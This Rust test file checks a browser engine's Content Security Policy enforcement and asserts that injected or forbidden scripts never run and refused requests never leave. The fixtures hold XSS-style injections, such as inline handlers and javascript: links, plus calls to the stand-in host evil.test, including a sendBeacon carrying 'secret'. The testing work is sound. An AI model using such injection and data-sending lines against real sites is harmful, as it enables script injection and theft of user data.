//! A page's content security policy (spec 182): code it refuses does not run, requests it
//! refuses do not leave, documents made without a request inherit it, and the page is told.

mod common;

use common::*;
use pageon::{Action, LoadOptions, Session, Tab};
use pageon_env::Exchange;

const TOP: &str = "https://a.test/";
type Page<'s> = Tab<'s, Capture>;

fn session(policy: &str, body: &str, more: Vec<Exchange>) -> Session<Capture> {
    let headers = [
        ("content-type", "text/html"),
        ("content-security-policy", policy),
    ];
    let mut all = vec![page(TOP, 200, &headers, body)];
    all.extend(more);
    Session::new(Capture::new(site(all)))
}

fn open(s: &Session<Capture>) -> Page<'_> {
    let mut tab = s
        .open(TOP, LoadOptions::default())
        .unwrap_or_else(|e| panic!("{e}"));
    tab.observe();
    tab
}

fn js(url: &str, body: &str) -> Exchange {
    page(
        url,
        200,
        &[
            ("content-type", "text/javascript"),
            ("access-control-allow-origin", "*"),
        ],
        body,
    )
}

fn out(tab: &Page<'_>) -> String {
    text_of(tab.document(), "out")
}

fn errors(tab: &Page<'_>) -> String {
    let errors = tab.document().errors();
    errors
        .iter()
        .map(|e| format!("{} {}\n", e.kind, e.message))
        .collect()
}

/// Writes each entry into `#out`.
const LOG: &str = "<div id=out></div><script nonce=n>function log(t) { out.textContent += t + ';'; }
  document.addEventListener('securitypolicyviolation', e => log(e.effectiveDirective + ' ' + e.blockedURI));</script>";

#[test]
fn only_what_the_policy_names_runs() {
    let body = format!(
        "{LOG}<script>log('INJECTED')</script>
         <img src=x onerror=\"log('HANDLER')\"><button onclick=\"log('CLICK')\">Go</button>
         <a href=\"javascript:log('ADDRESS')\">Link</a>
         <script nonce=n src=/own.js onload=\"0\"></script>
         <script src=https://evil.test/x.js></script>
         <script type=module>log('MODULE')</script>
         <script nonce=n type=module>import '/lib.js'; log('module');</script>
         <script nonce=n x x src=/twice.js></script>
         <script nonce=n>
           try {{ eval('log(1)') }} catch (e) {{ log(e.name) }}
           try {{ new Function('log(2)') }} catch (e) {{ log(e.name) }}
           log('timer ' + setTimeout('log(3)', 0));
           WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])).then(() => log('WASM'), e => log(e.name));
           const s = document.createElement('script'); s.textContent = \"log('INSERTED')\"; document.body.append(s);
           const t = document.createElement('script'); t.nonce = 'n'; t.textContent = \"log('inserted')\"; document.body.append(t);
         </script>"
    );
    let s = session(
        "script-src 'nonce-n'",
        &body,
        vec![
            js("https://a.test/own.js", "log('own')"),
            js("https://a.test/lib.js", "log('lib')"),
            js("https://a.test/twice.js", "log('TWICE')"),
            js("https://evil.test/x.js", "log('EVIL')"),
        ],
    );
    let mut tab = open(&s);
    let go = find(&tab.observe_full(), "button", "Go");
    tab.act(Action::Click(go)).unwrap_or_else(|e| panic!("{e}"));
    let link = find(&tab.observe_full(), "link", "Link");
    tab.act(Action::Click(link))
        .unwrap_or_else(|e| panic!("{e}"));
    let o = out(&tab);
    for word in [
        "own;",
        "lib;",
        "module;",
        "inserted;",
        "timer 0;",
        "CompileError;",
    ] {
        assert!(o.contains(word), "{word}: {o}");
    }
    assert_eq!(o.matches("EvalError;").count(), 2, "{o}");
    for word in [
        "INJECTED", "HANDLER", "CLICK", "ADDRESS", "EVIL", "MODULE", "TWICE", "WASM", "INSERTED",
        "1;", "3;",
    ] {
        assert!(!o.contains(word), "{word}: {o}");
    }
    for told in [
        "script-src-elem inline;",
        "script-src-attr inline;",
        "script-src-elem https://evil.test/x.js;",
        "script-src eval;",
        "script-src wasm-eval;",
    ] {
        assert!(o.contains(told), "{told}: {o}");
    }
    assert!(!s.env().urls().iter().any(|u| u.contains("evil.test")));
    let e = errors(&tab);
    assert!(
        e.contains("policy Loading the script 'https://evil.test/x.js' violates the following Content Security Policy directive: \"script-src 'nonce-n'\""),
        "{e}"
    );
    assert!(!e.contains("failed to load"), "told once: {e}");
}

#[test]
fn refused_requests_do_not_leave() {
    let body = "<base href=https://evil.test/><div id=out></div><script nonce=n>
        const log = t => out.textContent += t + ';';
        log(document.baseURI);
        fetch('https://evil.test/f').catch(e => log('fetch ' + e.name));
        fetch('/hop').catch(e => log('hop ' + e.name));
        const x = new XMLHttpRequest(); x.onerror = () => log('xhr'); x.open('GET', 'https://evil.test/x'); x.send();
        navigator.sendBeacon('https://evil.test/b', 'secret');
        try { new WebSocket('wss://evil.test/w').onerror = () => log('ws'); } catch (e) { log('ws') }
        new EventSource('https://evil.test/e').onerror = () => log('es');
        const l = document.createElement('link'); l.rel = 'preload'; l.as = 'image'; l.href = 'https://evil.test/i';
        l.onerror = () => log('image'); document.head.append(l);
        fetch('/ok').then(r => r.text()).then(log);
      </script><iframe src=https://evil.test/frame></iframe><iframe src=/hopframe></iframe>
      <form action=https://evil.test/form><button>Send</button></form>
      <form action=/formhop><button>Hop</button></form>";
    let s = session(
        "default-src 'self'; script-src 'nonce-n'; form-action 'self'; base-uri 'none'",
        body,
        vec![
            redirect("https://a.test/hop", "https://evil.test/hopped"),
            redirect("https://a.test/hopframe", "https://evil.test/framed"),
            redirect("https://a.test/formhop?", "https://evil.test/formed"),
            html("https://a.test/ok", "fine"),
        ],
    );
    let mut tab = open(&s);
    let o = out(&tab);
    for word in [
        "https://a.test/;",
        "fetch TypeError;",
        "hop TypeError;",
        "xhr;",
        "ws;",
        "es;",
        "image;",
        "fine;",
    ] {
        assert!(o.contains(word), "{word}: {o}");
    }
    let send = find(&tab.observe_full(), "button", "Send");
    tab.act(Action::Click(send))
        .unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(tab.document().final_url(), TOP);
    let hop = find(&tab.observe_full(), "button", "Hop");
    let refused = tab.act(Action::Click(hop));
    assert!(
        refused.is_err_and(|e| e.to_string().contains("form-action")),
        "the redirect of a form is refused"
    );
    let urls = s.env().urls();
    assert!(!urls.iter().any(|u| u.contains("evil.test")), "{urls:?}");
    let e = errors(&tab);
    for directive in [
        "connect-src",
        "img-src",
        "frame-src",
        "form-action",
        "base-uri",
    ] {
        assert!(e.contains(directive), "{directive}: {e}");
    }
}

#[test]
fn a_meta_policy_holds_from_where_it_stands() {
    let body = "<head><script>window.before = 'before'</script>
        <meta http-equiv=content-security-policy content=\"script-src 'nonce-n'\">
        <script>window.after = 'AFTER'</script></head>
        <div id=out></div><meta http-equiv=content-security-policy content=\"script-src 'none'\">
        <script nonce=n>out.textContent = window.before + ' ' + window.after</script>";
    let s = Session::new(Capture::new(site(vec![html(TOP, body)])));
    assert_eq!(out(&open(&s)), "before undefined");
}

#[test]
fn several_policies_all_count_and_reports_do_not() {
    let body = "<div id=out>none</div><script nonce=n>out.textContent = 'RAN'</script>";
    let both = "script-src 'nonce-n', script-src 'self'";
    assert_eq!(out(&open(&session(both, body, vec![]))), "none");
    let headers = [
        ("content-type", "text/html"),
        ("content-security-policy-report-only", "script-src 'none'"),
    ];
    let s = Session::new(Capture::new(site(vec![page(TOP, 200, &headers, body)])));
    assert_eq!(out(&open(&s)), "RAN");
}

#[test]
fn strict_dynamic_trusts_what_trusted_scripts_load() {
    let body = "<div id=out></div><script nonce=n>
        const s = document.createElement('script'); s.src = 'https://cdn.test/a.js'; document.body.append(s);
        import('https://cdn.test/m.js');
      </script><script src=https://cdn.test/parsed.js></script>";
    let s = session(
        "script-src 'nonce-n' 'strict-dynamic' https:",
        body,
        vec![
            js("https://cdn.test/a.js", "out.textContent += 'a;'"),
            js("https://cdn.test/m.js", "out.textContent += 'm;'"),
            js("https://cdn.test/parsed.js", "out.textContent += 'PARSED;'"),
        ],
    );
    let o = out(&open(&s));
    assert!(
        o.contains("a;") && o.contains("m;") && !o.contains("PARSED"),
        "{o}"
    );
}

#[test]
fn documents_made_without_a_request_inherit() {
    let body = format!(
        "{LOG}<iframe srcdoc=\"<script>parent.log('SRCDOC')</script><script nonce=n>parent.log('srcdoc')</script>\"></iframe>
         <script nonce=n>
           const f = document.createElement('iframe'); document.body.append(f);
           try {{ f.contentWindow.eval('1'); log('EMPTY') }} catch (e) {{ log('empty ' + e.name) }}
           const code = \"try {{ eval('1'); postMessage('WORKER') }} catch (e) {{ postMessage('worker ' + e.name) }}\";
           const w = new Worker(URL.createObjectURL(new Blob([code]))); w.onmessage = e => log(e.data);
           const own = URL.createObjectURL(new Blob([\"postMessage('module')\"], {{type: 'text/javascript'}}));
           new Worker(own, {{type: 'module'}}).onmessage = e => log(e.data);
         </script><button>Open</button>
         <script nonce=n>document.querySelector('button').onclick = () => {{
           const w = window.open('about:blank'); log(w ? 'tab' : 'no tab'); }}</script>"
    );
    let s = session("script-src 'nonce-n'; worker-src blob:", &body, vec![]);
    let o = out(&open(&s));
    for word in [
        "srcdoc;",
        "empty EvalError;",
        "worker EvalError;",
        "module;",
    ] {
        assert!(o.contains(word), "{word}: {o}");
    }
    for word in ["SRCDOC", "EMPTY", "WORKER"] {
        assert!(!o.contains(word), "{word}: {o}");
    }
    // A worker the policy does not name is not made.
    let body = "<div id=out></div><script nonce=n>
        const w = new Worker('/w.js'); w.onerror = () => out.textContent = 'refused';</script>";
    let s = session(
        "script-src 'nonce-n'",
        body,
        vec![js("https://a.test/w.js", "")],
    );
    assert_eq!(out(&open(&s)), "refused");
    assert_eq!(s.env().urls().len(), 1);
}

#[test]
fn insecure_subresources_are_upgraded() {
    let s = session(
        "upgrade-insecure-requests",
        "<div id=out></div><script src=http://cdn.test/a.js></script>",
        vec![js("https://cdn.test/a.js", "out.textContent = 'secure'")],
    );
    assert_eq!(out(&open(&s)), "secure");
}

#[test]
fn a_script_is_what_its_integrity_says() {
    let good = "sha256-Le+rsKU4GslL6WTPGgq0H0IPUwyGjQZhsekDTtzMJOg=";
    let body = format!(
        "<div id=out></div><script src=/a.js integrity=\"{good}\"></script>
         <script src=/b.js integrity=\"{good}\" onerror=\"out.textContent += 'refused'\"></script>"
    );
    let s = Session::new(Capture::new(site(vec![
        html(TOP, &body),
        js("https://a.test/a.js", "out.textContent = 'one;'"),
        js("https://a.test/b.js", "out.textContent = 'TWO;'"),
    ])));
    assert_eq!(out(&open(&s)), "one;refused");
}

#[test]
fn parsed_scripts_say_how_they_loaded() {
    let body = "<div id=out></div><script src=/a.js onload=\"out.textContent += 'load;'\"></script>
        <script src=/none.js onerror=\"out.textContent += 'error;'\"></script>
        <script defer src=/a.js onload=\"out.textContent += 'deferred;'\"></script>";
    let s = Session::new(Capture::new(site(vec![
        html(TOP, body),
        js("https://a.test/a.js", "window.a = 1"),
        js("https://a.test/a.js", "window.a = 1"),
    ])));
    assert_eq!(out(&open(&s)), "load;error;deferred;");
}

/// `sandbox` in a response's policy holds as it does on an `<iframe>`.
#[test]
fn a_response_may_sandbox_its_page() {
    let body = format!(
        "{LOG}<script nonce=n>log(origin); try {{ localStorage.x = 1 }} catch (e) {{ log(e.name) }}
         try {{ navigator.serviceWorker }} catch (e) {{ log(e.name) }}</script>"
    );
    let s = session("sandbox allow-scripts", &body, vec![]);
    assert_eq!(out(&open(&s)), "null;SecurityError;SecurityError;");
    let s = session("sandbox", &body, vec![]);
    let tab = open(&s);
    assert_eq!(out(&tab), "");
    // Two policies: only what both allow. A `<meta>` has no say.
    let both = "sandbox allow-scripts allow-same-origin, sandbox allow-scripts";
    let s = session(both, &body, vec![]);
    assert!(out(&open(&s)).starts_with("null;"));
    let meta = format!(
        "<meta http-equiv=content-security-policy content='sandbox'>{LOG}<script nonce=n>log(origin)</script>"
    );
    let s = session("img-src *", &meta, vec![]);
    assert_eq!(out(&open(&s)), "https://a.test;");
}

#[test]
fn a_dedicated_worker_has_the_policies_its_script_came_with() {
    let body = format!(
        "{LOG}<script nonce=n>for (const type of ['classic', 'module'])
         new Worker('/w.js', {{type}}).onmessage = e => log(e.data);</script>"
    );
    let strict = page(
        "https://a.test/w.js",
        200,
        &[
            ("content-type", "text/javascript"),
            ("content-security-policy", "connect-src 'none'"),
        ],
        "fetch('/data').then(() => postMessage('SENT'), () => postMessage('held'))",
    );
    let s = session("img-src *", &body, vec![strict.clone(), strict]);
    assert_eq!(out(&open(&s)), "held;held;");
    assert!(!s.env().urls().iter().any(|u| u.contains("/data")));
}
